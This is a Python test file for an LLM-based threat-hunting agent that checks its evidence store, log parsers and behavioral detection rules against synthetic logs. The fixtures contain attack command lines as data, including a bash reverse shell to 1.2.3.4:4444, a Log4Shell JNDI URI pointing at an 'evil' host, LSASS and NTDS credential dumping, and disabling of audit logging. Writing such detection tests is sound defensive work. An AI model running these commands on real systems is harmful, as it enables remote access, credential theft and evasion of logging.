        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v12_reg", idx_p, data_d)
            ev = EvidenceStore(root / "ev.db", scenario_id="v12_reg", run_id="r1")

            # P1 #6: Opening existing EvidenceStore with wrong scenario_id raises ValueError
            with self.assertRaises(ValueError):
                EvidenceStore(root / "ev.db", scenario_id="other_scen", run_id="r1")

            # P1 #1 + P2 #10: add_step -> build_tactic_mapper_messages works without KeyError and produces valid JSON even with 45+ items
            for i in range(48):
                did = f"pr-{(i % 6) + 1:04d}"
                ev.register_evidence(
                    did,
                    host="WKS-01",
                    source="ecar",
                    kind="start",
                    summary="A" * 120,
                    status="confirmed",
                )
            ev.apply_patch_ops(
                op_id="op_step_1",
                actor="chain_investigator",
                ops=[
                    {"op": "add_step", "step_id": "S1", "title": "Initial exec", "ev_ids": ["pr-0001", "pr-0002"]},
                    {"op": "set_ta", "ta": "TA0002", "top_ev_ids": ["pr-0001"], "reason": "exec"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            tm_msgs = build_tactic_mapper_messages(scenario_id="v12_reg", evidence_store=ev, tier1_tas=[])
            parsed_tm = json.loads(tm_msgs[1]["content"])
            self.assertIn("attack_steps", parsed_tm)
            self.assertEqual(parsed_tm["attack_steps"][0]["step"], "S1")
            self.assertEqual(parsed_tm["current_ta_claims"], {"TA0002": ["E001"]})

            # P1 #4: Explicitly retracted evidence and removed TAs must NOT be resurrected by Stage 0 fallback
            ev.apply_patch_ops(
                op_id="op_retract_all",
                actor="precision_auditor",
                ops=[
                    {"op": "retract_ev", "ev_ids": ["pr-0001", "pr-0002", "pr-0003", "pr-0004", "pr-0005", "pr-0006"], "reason": "FP"},
                    {"op": "remove_ta", "ta": "TA0002"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            pred_empty, _ = build_and_validate_prediction(
                evidence_store=ev,
                log_store=ls,
                fallback_stage0_ids=["pr-0001"],
                fallback_stage0_tas={"TA0002": ["pr-0001"]},
            )
            self.assertEqual(pred_empty["physical_id_set"], [])
            self.assertEqual(pred_empty["ta_physical_ids"], {})
            ev.close()

            # P1 #5 + P2 #13: Bad JSON line is isolated; RFC3164 dms & namespaced XML are parsed
            bad_json = root / "ecar.json"
            bad_json.write_text(
                '{"hostname":"h1","timestamp_ms":1704067200000,"object":"PROCESS","action":"START","properties":{"image_path":"/bin/sh"}}\n'
                '{NOT_VALID_JSON\n'
                '{"hostname":"h1","timestamp_ms":1704067201000,"object":"PROCESS","action":"START","properties":{"image_path":"/bin/id"}}\n',
                encoding="utf-8",
            )
            warns: list[str] = []
            rows = list(_iter_file_normalized(bad_json, host_hint="h1", warnings=warns, line_map={1: "p1", 2: "p2", 3: "p3"}))
            self.assertEqual(len(rows), 3)
            self.assertEqual(rows[0][1]["dimg"], "/bin/sh")
            self.assertEqual(rows[1][1], {})
            self.assertEqual(rows[2][1]["dimg"], "/bin/id")
            self.assertTrue(any("did=p2" in w for w in warns))

            self.assertIsNone(_milliseconds("Mar  4 12:34:56"))
            self.assertEqual(len(XML_EVENT_RE.findall("<ns0:Event><System/></ns0:Event>")), 1)

            # P2 #12: ProvenanceGraph uses canonical parent-child keys & flow:sip:dip:dport
            u_db = root / "u.db"
            conn = sqlite3.connect(str(u_db))
            conn.execute(
                "CREATE TABLE logs (did TEXT, dhost TEXT, dms INTEGER, dsource TEXT, dkind TEXT, dkey TEXT, dproc TEXT, dparentproc TEXT, dimg TEXT, dfile TEXT, duser TEXT, dlogon TEXT, dsrcip TEXT, ddstip TEXT, ddport TEXT, duid TEXT, dfuid TEXT, dquery TEXT, dcmd TEXT, dconnuids TEXT)"
            )
            conn.execute(
                "INSERT INTO logs VALUES ('d1','h1',1000,'ecar','start','ecar:h1:p10','p10','','/bin/bash','','','','','','','','','','','')"
            )
            conn.execute(
                "INSERT INTO logs VALUES ('d2','h1',1100,'ecar','start','ecar:h1:p20','p20','p10','/bin/curl','','','','10.0.0.1','1.2.3.4','443','','','','','')"
            )
            conn.execute(
                "INSERT INTO logs VALUES ('d3','h2',1100,'ecar','connect','ecar:h2:p30','p30','','/bin/nc','','','','10.0.0.2','1.2.3.4','443','','','','','')"
            )
            conn.commit()
            conn.close()
            pg = ProvenanceGraph(u_db)
            self.assertTrue(any(e[0] == "proc:h1:ecar:p10" for e in pg.adj.get("proc:h1:ecar:p20", [])))
            self.assertTrue(any(e[0] == "flow:10.0.0.1:1.2.3.4:443" for e in pg.adj.get("proc:h1:ecar:p20", [])))
            self.assertTrue(any(e[0] == "flow:10.0.0.2:1.2.3.4:443" for e in pg.adj.get("proc:h2:ecar:p30", [])))

            # P1 #2 + P2 #9: triage_scout empty anchors cannot skip investigation & disallowed tool cannot mutate store
            from submission_agent.langgraph_agent import LangGraphThreatHunter
            from submission_agent.llm_client import CompetitionLLMClient

            class _TriageMockLLM(CompetitionLLMClient):
                @property
                def is_configured(self) -> bool:
                    return True

                def chat_completion(self, **kwargs: Any) -> Any:
                    return _make_mock_response(
                        finish_reason="tool_calls",
                        tool_calls=[
                            ("bad1", "update_prediction_patch", {"ops": [{"op": "confirm_ev", "ev_ids": ["pr-0001"]}]}),
                            ("ok1", "submit_triage_brief", {"anchor_ev_ids": [], "attack_hypothesis": "empty", "tier1_clean_only": True}),
                        ],
                    )

            h2 = LangGraphThreatHunter(
                log_store=ls,
                llm_client=_TriageMockLLM(available_models=["glm-5.3-flash"]),
                workdir=root / "h2",
                run_id="r2",
            )
            h2._tier1_ev_ids = ["E001"]
            from submission_agent.local_tools import LocalToolExecutor
            h2.executor = LocalToolExecutor(
                log_store=ls,
                evidence_store=h2.evidence_store,
                db_path=None,
                provenance_graph=pg,
                available_columns=[],
            )
            rev_before = h2.evidence_store.latest_rev_id()
            t_out = h2.node_triage_scout({})
            self.assertFalse(t_out["skip_investigation"])
            self.assertEqual(h2.evidence_store.latest_rev_id(), rev_before)
            h2.evidence_store.close()

            # P1 #3: Behavioral A18/A19/A20 rules match novel IP 203.0.113.99 via self-signed IP-CN cert
            ur = json.loads((Path(__file__).resolve().parent.parent / "rules" / "curated" / "unified_rules.json").read_text(encoding="utf-8"))
            a18_20 = [r for r in ur if r["title"].startswith(("A18 ", "A19 ", "A20 "))]
            self.assertEqual(len(a18_20), 3)
            bdb = root / "behav.db"
            bconn = sqlite3.connect(str(bdb))
            bconn.execute(
                "CREATE TABLE logs (did TEXT, dsource TEXT, dimg TEXT, dcmd TEXT, dkind TEXT, dprotocol TEXT, ddport TEXT, dsport TEXT, dsrcip TEXT, ddstip TEXT, dnetworkservice TEXT, dsensor TEXT, duid TEXT, dfuid TEXT, dmime TEXT, dconnuids TEXT, dquery TEXT, dfile TEXT, dkey TEXT, dms INTEGER)"
            )
            bconn.execute("INSERT INTO logs VALUES ('d_e1','ecar','/usr/bin/java','java -jar /opt/app/agent.jar','connect','tcp','443','51000','10.1.1.5','203.0.113.99','','','','','','','','','ecar:h1:99',1000)")
            bconn.execute("INSERT INTO logs VALUES ('d_zc','zeek_conn','','','conn','tcp','443','51000','10.1.1.5','203.0.113.99','ssl','s1','U1','','','','','','',1000)")
            bconn.execute("INSERT INTO logs VALUES ('d_zs','zeek_ssl','','','ssl','','','','','','','s1','U1','','','','','','',1001)")
            bconn.execute("INSERT INTO logs VALUES ('d_zf','zeek_files','','','','','','','','','','s1','','F1','application/pkix-cert','|U1|','','','',1002)")
            bconn.execute("INSERT INTO logs VALUES ('d_zx','zeek_x509','','','','','','','','','','s1','','F1','','','cn=203.0.113.99','cn=203.0.113.99','',1003)")
            bconn.commit()
            matched_dids = set()
            for rule in a18_20:
                for row in bconn.execute(rule["rule"][0]).fetchall():
                    matched_dids.add(row[0])
            bconn.close()
            self.assertEqual(matched_dids, {"d_e1", "d_zc", "d_zs", "d_zf", "d_zx"})

    def test_10_v13_judgment_logic_and_expanded_rule_buckets(self) -> None:
        from submission_agent.evidence_store import EvidenceStore
        from submission_agent.judgment_helpers import (
            audit_ta_evidence_consistency,
            compute_chain_gap_hints,
            compute_evidence_risk_diagnostics,
            has_unexplained_stage0_leads,
        )
        from submission_agent.log_store import ScenarioLogStore
        from submission_agent.zircolite_tool import ZircoliteRunner, discover_rulesets, split_rulesets_by_log_type

        # 1. P0: has_unexplained_stage0_leads
        prof = {
            "tier2_sigma_seeds": [{"rule": "BadCmd", "ev_ids": ["E001", "E009"]}],
            "rita_hits": [{"cat": "beacon", "ev_id": "E010"}],
        }
        has_u, leads = has_unexplained_stage0_leads(prof, ["E001"])
        self.assertTrue(has_u)
        self.assertTrue(any("E009" in x for x in leads))
        self.assertTrue(any("E010" in x for x in leads))
        has_u2, _ = has_unexplained_stage0_leads(prof, ["E001", "E009", "E010"])
        self.assertFalse(has_u2)
        # Weak web_linux_zeek_hits alone must NOT trigger hard blocking
        has_u_weak, _ = has_unexplained_stage0_leads({"web_linux_zeek_hits": [{"rule": "w", "ev_id": "E099"}]}, ["E001"])
        self.assertFalse(has_u_weak)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v13_scen", idx_p, data_d)
            ev = EvidenceStore(root / "ev13.db", scenario_id="v13_scen", run_id="r1")

            # Build synthetic unified.db with 3 hosts where svchost.exe is fleet-wide prevalent
            udb = root / "u13.db"
            conn = sqlite3.connect(str(udb))
            conn.execute(
                "CREATE TABLE logs (did TEXT, dhost TEXT, dms INTEGER, dsource TEXT, dkind TEXT, dimg TEXT, dfile TEXT, ddstip TEXT)"
            )
            for idx_i in range(25):
                h = f"wks-0{(idx_i % 3) + 1}"
                conn.execute(
                    "INSERT INTO logs VALUES (?, ?, ?, 'ecar', 'start', 'C:\\\\Windows\\\\System32\\\\svchost.exe', '', '')",
                    (f"bg-{idx_i}", h, 1000 + idx_i),
                )
            conn.execute("INSERT INTO logs VALUES ('pr-0001', 'wks-01', 2000, 'ecar', 'start', 'C:\\\\temp\\\\evil.exe', '', '')")
            conn.execute("INSERT INTO logs VALUES ('pr-0002', 'wks-02', 2500, 'ecar', 'connect', 'C:\\\\temp\\\\beacon.exe', '', '198.51.100.5')")
            conn.execute("INSERT INTO logs VALUES ('pr-0004', 'wks-01', 1500, 'ecar', 'start', 'C:\\\\Windows\\\\System32\\\\svchost.exe', '', '')")
            conn.execute("INSERT INTO logs VALUES ('z1', 'wks-02', 2505, 'zeek_ssl', 'ssl', '', '', '198.51.100.5')")
            conn.commit()
            conn.close()

            ev.register_evidence("pr-0001", host="wks-01", ts_ms=2000, source="ecar", kind="start", summary="evil.exe", status="confirmed")
            ev.register_evidence("pr-0002", host="wks-02", ts_ms=2500, source="ecar", kind="connect", summary="beacon connect", status="confirmed")
            ev.register_evidence("pr-0004", host="wks-01", ts_ms=1500, source="ecar", kind="start", summary="svchost.exe", status="confirmed")

            # 2. P0: compute_chain_gap_hints (multi-host without lateral + connect without zeek + missing steps)
            gaps = compute_chain_gap_hints(udb, ev)
            gap_types = {g["gap"] for g in gaps}
            self.assertIn("missing_lateral_bridge", gap_types)
            self.assertIn("missing_network_corroboration", gap_types)
            self.assertIn("missing_attack_steps", gap_types)

            # 3. P0: compute_evidence_risk_diagnostics flags high_host_prevalence on pr-0004 (E003)
            diag = compute_evidence_risk_diagnostics(
                udb,
                ev,
                {"isolated_ev_ids": ["E003"]},
                tier1_ev_ids=["E001"],
            )
            self.assertTrue(diag["has_high_risk_non_tier1"])
            by_ev = {x["ev_id"]: x for x in diag["flagged_items"]}
            self.assertTrue(by_ev["E003"]["high_host_prevalence"])
            self.assertTrue(by_ev["E003"]["isolated_in_graph"])

            # 4. P0: audit_ta_evidence_consistency flags mismatched TA0006 on evil.exe
            ev.apply_patch_ops(
                op_id="op_ta_bad",
                actor="chain_investigator",
                ops=[{"op": "set_ta", "ta": "TA0006", "top_ev_ids": ["pr-0001"], "reason": "guess"}],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            ta_warns = audit_ta_evidence_consistency(ev, udb)
            self.assertTrue(any(w["ta"] == "TA0006" and w["issue"] == "weak_or_mismatched_evidence" for w in ta_warns))

            # Anchor-preservation merge in node_apply_tactic_patch keeps existing confirmed anchor first
            from submission_agent.langgraph_agent import LangGraphThreatHunter
            from submission_agent.llm_client import CompetitionLLMClient
            h_merge = LangGraphThreatHunter(
                log_store=ls,
                llm_client=CompetitionLLMClient(available_models=["glm-5.3-flash"]),
                workdir=root / "h_merge",
                run_id="r_m",
            )
            h_merge.evidence_store.apply_patch_ops(
                op_id="op_init_ta",
                actor="stage0",
                ops=[
                    {"op": "confirm_ev", "ev_ids": ["pr-0001", "pr-0002"], "reason": "ok"},
                    {"op": "set_ta", "ta": "TA0003", "top_ev_ids": ["pr-0001"], "reason": "persist"},
                    {"op": "set_ta", "ta": "TA0002", "top_ev_ids": ["pr-0002"], "reason": "old ta"},
                ],
                valid_did_checker=lambda d: d in ls.id_to_loc,
            )
            h_merge.node_apply_tactic_patch(
                {
                    "pending_tactic_ops": [
                        {"op": "set_ta", "ta": "TA0003", "top_ev_ids": ["E002"], "reason": "overwrite attempt"},
                        {"op": "remove_ta", "ta": "TA0002"},
                    ]
                }
            )
            claims_after = h_merge.evidence_store.get_ta_claims()
            self.assertEqual(claims_after["TA0003"]["top_ev_ids"], ["E001", "E002"])
            self.assertNotIn("TA0002", claims_after)
            h_merge.evidence_store.close()
            ev.close()

            # 5. P1: discover_rulesets returns BOTH rulesets & split produces all 10 buckets
            rules_dir = Path(__file__).resolve().parent.parent / "rules"
            rs_list = discover_rulesets(rules_dir)
            self.assertEqual([p.name for p in rs_list], ["final_rules.json", "sigma_high_precision.json"])
            buckets = split_rulesets_by_log_type(rs_list, root / "routed10")
            for b in ("sysmon", "security", "linux", "linux_auth", "web", "zeek_dns", "zeek_http", "zeek_ssl_x509", "zeek_smtp", "zeek_files_pe"):
                self.assertIn(b, buckets, f"Missing bucket {b}")
                self.assertTrue(buckets[b].is_file())

            # _stage_syslog_bucket_jsonl stages syslog.log cleanly
            sys_dir = data_d / "LNX-01"
            sys_dir.mkdir(parents=True, exist_ok=True)
            (sys_dir / "syslog.log").write_text(
                "Mar  4 12:34:56 lnx-01 sshd[123]: Accepted password for root from 10.0.0.5 port 22 ssh2\n",
                encoding="utf-8",
            )
            idx_obj = json.loads(idx_p.read_text(encoding="utf-8"))
            idx_obj["pr-sys1"] = {"filepath": "data/LNX-01/syslog.log", "linenumber": 1}
            idx_p.write_text(json.dumps(idx_obj), encoding="utf-8")
            ls_sys = ScenarioLogStore("v13_sys", idx_p, data_d)
            zr = ZircoliteRunner(ls_sys, root / "zr13")
            sys_out = root / "sys.jsonl"
            self.assertEqual(zr._stage_syslog_bucket_jsonl(["data/LNX-01/syslog.log"], sys_out), 1)
            s_rec = json.loads(sys_out.read_text(encoding="utf-8").splitlines()[0])
            self.assertEqual(s_rec["app"], "sshd")
            self.assertEqual(s_rec["physical_record_id"], "pr-sys1")

            # 6. P1: discover_unified_rules returns both unified_rules.json and behavioral_unified_rules.json (B01-B16)
            from submission_agent.unified_engine import UnifiedZircoliteEngine
            u_eng = UnifiedZircoliteEngine(ls_sys, root / "ue16", rules_dir=rules_dir)
            u_rules_paths, _ = u_eng.discover_unified_rules()
            self.assertEqual([p.name for p in u_rules_paths], ["unified_rules.json", "behavioral_unified_rules.json"])

            b_rules = json.loads((rules_dir / "curated" / "behavioral_unified_rules.json").read_text(encoding="utf-8"))
            self.assertEqual(len(b_rules), 28)
            bdb = root / "b_rules.db"
            bconn = sqlite3.connect(str(bdb))
            bconn.execute(
                "CREATE TABLE logs (did TEXT, dsource TEXT, dhost TEXT, dkind TEXT, deid TEXT, dimg TEXT, dparent TEXT, dcmd TEXT, dfile TEXT, dquery TEXT, duser TEXT, dmethod TEXT, dstatus TEXT, dlogontype TEXT, dsrcip TEXT, ddstip TEXT, ddport TEXT, dprotocol TEXT, dgrantedaccess TEXT, dticketenc TEXT, dorigbytes TEXT, drespbytes TEXT, dms INTEGER, dpid TEXT DEFAULT '', duri TEXT DEFAULT '', dsport TEXT DEFAULT '', dsensor TEXT DEFAULT '', duid TEXT DEFAULT '', dservice TEXT DEFAULT '', ddetails TEXT DEFAULT '')"
            )
            def ins(did, dsource, dhost, dkind, deid, dimg, dparent, dcmd, dfile, dquery, duser, dmethod, dstatus, dlogontype, dsrcip, ddstip, ddport, dprotocol, dgrantedaccess, dticketenc, dorigbytes, drespbytes, dms, dpid='', duri='', dsport='', dsensor='', duid='', dservice='', ddetails=''):
                bconn.execute(
                    "INSERT INTO logs VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                    (did, dsource, dhost, dkind, deid, dimg, dparent, dcmd, dfile, dquery, duser, dmethod, dstatus, dlogontype, dsrcip, ddstip, ddport, dprotocol, dgrantedaccess, dticketenc, dorigbytes, drespbytes, dms, dpid, duri, dsport, dsensor, duid, dservice, ddetails),
                )
            # B01
            ins('b1_w','web','h1','web','','','','','','','','post','200','','','','','','','','','',1000)
            ins('b1_p','ecar','h1','start','','/bin/bash','nginx','bash -c id','','','','','','','','','','','','','','',2000)
            # B02
            ins('b2','ecar','h1','start','','rundll32.exe','','rundll32 comsvcs.dll, minidump 123 out.dmp','','','','','','','','','','','','','','',3000)
            # B03
            ins('b3','security','dc1','ad','4662','','','object access 1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','','','eviladmin','','','','','','','','','','','',4000)
            # B04
            ins('b4','ecar','lnx1','start','','/bin/bash','','bash -i >& /dev/tcp/1.2.3.4/4444 0>&1','','','','','','','','','','','','','','',5000)
            # B05
            ins('b5_l','security','srv1','login','4624','','','','','','admin','','','3','','','','','','','','',6000)
            ins('b5_s','security','srv1','service_install','7045','','','c:\\temp\\svc.exe','','','','','','','','','','','','','','',6100)
            # B06
            ins('b6','security','srv1','audit','1102','','','','','','','','','','','','','','','','','',7000)
            # B07
            ins('b7_l','security','srv2','login','4624','','','','','','admin','','','3','','','','','','','','',8000)
            ins('b7_p','ecar','srv2','start','','c:\\windows\\system32\\powershell.exe','c:\\windows\\system32\\wbem\\wmiprvse.exe','powershell -c whoami','','','','','','','','','','','','','','',8100)
            # B08
            ins('b8_l','security','srv3','login','4624','','','','','','admin','','','3','','','','','','','','',9000)
            ins('b8_t','security','srv3','sched_task','4698','','','schtasks /create /tn evil','','','','','','','','','','','','','','',9100)
            # B09
            for fi in range(5):
                ins(f"b9_f{fi}",'syslog','lnx2','login_fail','','','','','','','','','','','198.51.100.77','','','','','','','',10000 + fi * 100)
            ins('b9_ok','syslog','lnx2','login','','','','','','','root','','','','198.51.100.77','','','','','','','',11000)
            # B10
            ins('b10','sysmon','wks1','access','10','c:\\temp\\dump.exe','','','c:\\windows\\system32\\lsass.exe','','','','','','','','','','0x1410','','','',12000)
            # B11 (Kerberoasting burst: >=4 distinct SPNs in 60s)
            ins('b11','security','dc1','kerberos_tgs','4769','','','','mssqlsvc/db.corp:1433','','alice','','','','10.0.0.50','','','','','0x17','','',13000, dservice='mssqlsvc/db.corp:1433')
            ins('b11_2','security','dc1','kerberos_tgs','4769','','','','http/web.corp','','alice','','','','10.0.0.50','','','','','0x17','','',13100, dservice='http/web.corp')
            ins('b11_3','security','dc1','kerberos_tgs','4769','','','','ftp/files.corp','','alice','','','','10.0.0.50','','','','','0x17','','',13200, dservice='ftp/files.corp')
            ins('b11_4','security','dc1','kerberos_tgs','4769','','','','smtp/mail.corp','','alice','','','','10.0.0.50','','','','','0x17','','',13300, dservice='smtp/mail.corp')
            ins('b11_5','security','dc1','kerberos_tgs','4769','','','','cifs/fs.corp','','alice','','','','10.0.0.50','','','','','0x17','','',13400, dservice='cifs/fs.corp')
            # B12
            ins('b12','ecar','dc1','start','','ntdsutil.exe','','ntdsutil "ac i ntds" ifm "create full c:\\temp" q q','','','','','','','','','','','','','','',14000)
            # B13
            ins('b13_x','zeek_x509','net1','x509','','','','','cn=203.0.113.88','cn=203.0.113.88','','','','','','','','','','','','',15000)
            ins('b13_c','ecar','wks2','connect','','/tmp/implant','','','','','','','','','','203.0.113.88','443','tcp','','','','',15100)
            # B14
            ins('b14_p','ecar','lnx3','start','','/usr/bin/tar','','tar czf /tmp/out.tgz /etc','','','','','','','','','','','','','','',16000)
            ins('b14_c','ecar','lnx3','connect','','/usr/bin/curl','','','','','','','','','10.0.0.14','198.51.100.88','443','tcp','','','','',16100)
            ins('b14_z','zeek_conn','net1','conn','','','','','','','','','','','10.0.0.14','198.51.100.88','443','tcp','','','9000000','10000',16500)
            # B15
            ins('b15','bash_history','lnx3','bash','','','','history -c','','','','','','','','','','','','','','',17000)
            # B16
            ins('b16','ecar','lnx3','write','','','','','/etc/systemd/system/evil.service','','','','','','','','','','','','','',18000)
            # B17 (G01) - uses b7_l & b7_p plus explicit b17_l/b17_p
            ins('b17_l','security','srv17','login','4624','','','','','','bob','','','10','10.1.2.3','','','','','','','',19000)
            ins('b17_p','sysmon','srv17','start','1','c:\\windows\\system32\\cmd.exe','c:\\windows\\system32\\wbem\\wmiprvse.exe','cmd /c whoami','','','','','','','','','','','','','','',19100)
            # B18 (G02)
            ins('b18_l','syslog','lnx18','login','','','','accepted publickey for ops from 10.9.9.9 port 22','','','ops','','','','10.9.9.9','','','','','','','',20000)
            ins('b18_p','ecar','lnx18','start','','/tmp/payload','','/tmp/payload','','','','','','','','','','','','','','',20100)
            # B20 (G06) - uses b1_w/b1_p + explicit GET jndi
            ins('b20_h','zeek_http','net1','http','','','','','','',' ','get','200','','10.0.0.5','198.51.100.20','80','','','','','',21000, duri='/app?x=${jndi:ldap://evil/a}')
            ins('b20_c','ecar','web20','connect','','/usr/bin/java','','','','','','','','','198.51.100.20','','','','','','','',21050)
            ins('b20_p','ecar','web20','start','','/bin/sh','/usr/bin/java','sh -c id','','','','','','','','','','','','','','',21100)
            # B21 (G07)
            ins('b21_w','ecar','web21','write','','/usr/sbin/nginx','','','/var/www/html/shell.php','','','','','','','','','','','','','',22000)
            ins('b21_h','web','web21','web','','','','','','','','get','200','','','','','','','','','',22100, duri='/shell.php')
            # B22 (G10)
            ins('b22_f','ecar','wks22','read','','/tmp/exfil','','','/home/user/secret.zip','','','','','','','','','','','','','',23000, dpid='222')
            ins('b22_c','ecar','wks22','connect','','/tmp/exfil','','','','','','','','','10.0.0.22','203.0.113.22','8443','tcp','','','','',23100, dpid='222', dsport='54321')
            ins('b22_z','zeek_conn','net1','conn','','','','','','','','','','','10.0.0.22','203.0.113.22','8443','tcp','','','600000','1000',23200, dsport='54321')
            # B23 (G11)
            ins('b23_w','sysmon','wks23','write','11','','','','c:\\users\\public\\evil.dll','','','','','','','','','','','','','',24000)
            ins('b23_l','sysmon','wks23','load','7','','','','c:\\users\\public\\evil.dll','','','','','','','','','','','','','',24100)
            # B24 (G12 incremental)
            ins('b24_a','ecar','wks24','start','','auditpol.exe','','auditpol /set /category:* /success:disable','','','','','','','','','','','','','','',25000)
            ins('b24_r','ecar','wks24','regset','','','','','hklm\\software\\microsoft\\windows defender\\exclusions\\paths\\c:\\temp','','','','','','','','','','','','','',25100)
            # B25 (G13a)
            ins('b25','sysmon','wks25','regset','13','','','','hklm\\software\\microsoft\\windows\\currentversion\\run\\updater','','','','','','','','','','','','','',26000, ddetails='c:\\users\\public\\updater.exe')
            # B26 (G13b)
            ins('b26','security','wks26','sched_task','4698','','','c:\\programdata\\task.exe','','','','','','','','','','','','','','',27000)
            # B27 (G14) & B28 (G15)
            ins('b27_w','sysmon','wks27','write','11','c:\\program files\\google\\chrome\\application\\chrome.exe','','','c:\\users\\alice\\downloads\\drop.exe','','','','','','','','','','','','','',28000)
            ins('b27_s','sysmon','wks27','start','1','c:\\users\\alice\\downloads\\drop.exe','c:\\program files\\google\\chrome\\application\\chrome.exe','','','','','','','','','','','','','','','',28100, dpid='2700')
            ins('b27_p','sysmon','wks27','write','11','c:\\users\\alice\\downloads\\drop.exe','','','c:\\users\\alice\\appdata\\roaming\\microsoft\\windows\\start menu\\programs\\startup\\evil.lnk','','','','','','','','','','','','','',28200, dpid='2700')
            ins('b27_c','sysmon','wks27','connect','3','c:\\users\\alice\\downloads\\drop.exe','','','','','','','','','10.0.0.27','203.0.113.27','443','tcp','','','','',28300, dpid='2700', dsport='51234')
            ins('b28_z','zeek_conn','net1','conn','','','','','','','','','','','10.0.0.27','203.0.113.27','443','tcp','','','','',28400, dsport='51234', dsensor='s1', duid='Cdrop27')
            ins('b28_h','zeek_http','net1','http','','','','','','','','','','','','','','','','','','',28500, dsensor='s1', duid='Cdrop27')
            bconn.commit()

            b_matched = set()
            for r in b_rules:
                for row in bconn.execute(r["rule"][0]).fetchall():
                    b_matched.add(row[0])
            bconn.close()
            expected_b = {
                "b1_w", "b2", "b3", "b4", "b5_s", "b6", "b7_p", "b8_t", "b9_ok",
                "b10", "b11", "b11_2", "b11_3", "b11_4", "b11_5", "b12", "b13_c", "b14_z", "b15", "b16",
                "b17_l", "b17_p", "b18_l", "b18_p",
                "b20_h", "b20_p", "b21_w", "b21_h", "b22_z", "b23_w", "b23_l",
                "b24_a", "b24_r", "b25", "b26",
                "b27_s", "b27_p", "b27_c", "b28_z", "b28_h",
            }
            self.assertEqual(b_matched, expected_b)

            # Verify ddetails extraction on Sysmon EID 13 & sigma_high_precision routing (26 rules)
            import xml.etree.ElementTree as ET
            from submission_agent.unified_engine import _parse_windows_xml_event
            ev_xml = ET.fromstring(
                '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
                '<System><Channel>Microsoft-Windows-Sysmon/Operational</Channel><EventID>13</EventID>'
                '<TimeCreated SystemTime="2024-01-01T00:00:00Z"/><Computer>WKS25</Computer></System>'
                '<EventData><Data Name="TargetObject">HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater</Data>'
                '<Data Name="Details">C:\\Users\\Public\\updater.exe</Data></EventData></Event>'
            )
            parsed_ev = _parse_windows_xml_event(ev_xml, "sysmon")
            self.assertEqual(parsed_ev.get("ddetails"), "C:\\Users\\Public\\updater.exe")
            hp_rules = json.loads((rules_dir / "curated" / "sigma_high_precision.json").read_text(encoding="utf-8"))
            hp_by_id = {r["id"]: r for r in hp_rules}
            self.assertEqual(hp_by_id["9377a203-6aa2-401f-9ce1-b52a60582d02"]["logsource"], {"product": "zeek", "service": "files"})
            self.assertEqual(hp_by_id["9377a203-6aa2-401f-9ce1-b52a60582d03"]["logsource"], {"product": "zeek", "service": "files"})
            self.assertEqual(hp_by_id["9377a203-6aa2-401f-9ce1-b52a60582d04"]["logsource"], {"product": "zeek", "service": "x509"})

    def test_wide24_high_precision_manifest(self) -> None:
        import hashlib
        rules_file = Path(__file__).resolve().parents[1] / "rules/curated/sigma_high_precision.json"
        rules = json.loads(rules_file.read_text(encoding="utf-8"))
        canonical = json.dumps(rules, sort_keys=True, ensure_ascii=False, separators=(",", ":")).encode()
        self.assertEqual(len(rules), 50)
        self.assertEqual(len({(rule["id"], rule["logsource"].get("service"), rule["title"]) for rule in rules}), len(rules))
        self.assertEqual(hashlib.sha256(canonical).hexdigest(), "eea7b37c9aa95d04b9a91462b6926022714daa6ed5a61e0a8640a7e74f01752b")

    def test_11_v15_structured_micro_kb(self) -> None:
        from submission_agent.attack_kb import lookup_tactic_guidance
        from submission_agent.evidence_store import EvidenceStore
        from submission_agent.judgment_helpers import (
            audit_ta_evidence_consistency,
            compute_evidence_risk_diagnostics,
            match_benign_baseline,
        )
        from submission_agent.local_tools import decode_security_semantics
        from submission_agent.log_store import ScenarioLogStore

        # 1. Benign baseline matcher
        self.assertIn("benign_readonly_cmd", match_benign_baseline({"dcmd": "powershell -Command Get-EventLog -LogName Application"}))
        self.assertIn("benign_parent_child", match_benign_baseline({"dparent": "services.exe", "dimg": "C:\\Windows\\System32\\svchost.exe"}))
        self.assertIn("trusted_root_ca", match_benign_baseline({"dquery": "cn=digicert global root g2, o=digicert inc"}))
        self.assertEqual(match_benign_baseline({"dcmd": "rundll32 comsvcs.dll, minidump 123 out.dmp"}), [])
        self.assertEqual(match_benign_baseline({"dquery": "cn=203.0.113.99"}), [])

        # 2. lookup_tactic_guidance returns boundaries and confusion_pairs
        g_ta3 = lookup_tactic_guidance("TA0003")
        self.assertIn("boundaries", g_ta3["TA0003"])
        self.assertIn("TA0005_vs_TA0003", g_ta3["TA0003"]["confusion_pairs"])
        g_ta112 = lookup_tactic_guidance("TA0112")
        self.assertIn("boundaries", g_ta112["TA0112"])
        g_side = lookup_tactic_guidance("sideload")
        self.assertIn("confusion_pairs", g_side)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            _, idx_p, data_d = _create_synthetic_scenario(root)
            ls = ScenarioLogStore("v15_kb", idx_p, data_d)
            ev = EvidenceStore(root / "ev15.db", scenario_id="v15_kb", run_id="r15")

            udb = root / "u15.db"
            conn = sqlite3.connect(str(udb))
            conn.execute(
                "CREATE TABLE logs (did TEXT, dhost TEXT, dms INTEGER, dsource TEXT, dkind TEXT, deid TEXT, dimg TEXT, dparent TEXT, dcmd TEXT, dfile TEXT, dquery TEXT, ddstip TEXT, dstatus TEXT, dlogontype TEXT)"
            )
            conn.execute("INSERT INTO logs VALUES ('pr-0001','wks-01',1000,'ecar','start','','C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe','services.exe','powershell Get-EventLog -Newest 10','','','','','')")
            conn.execute("INSERT INTO logs VALUES ('pr-0002','wks-01',1100,'ecar','load','','C:\\\\Users\\\\a\\\\Downloads\\\\app.exe','','','C:\\\\Users\\\\a\\\\Downloads\\\\version.dll','','','','')")
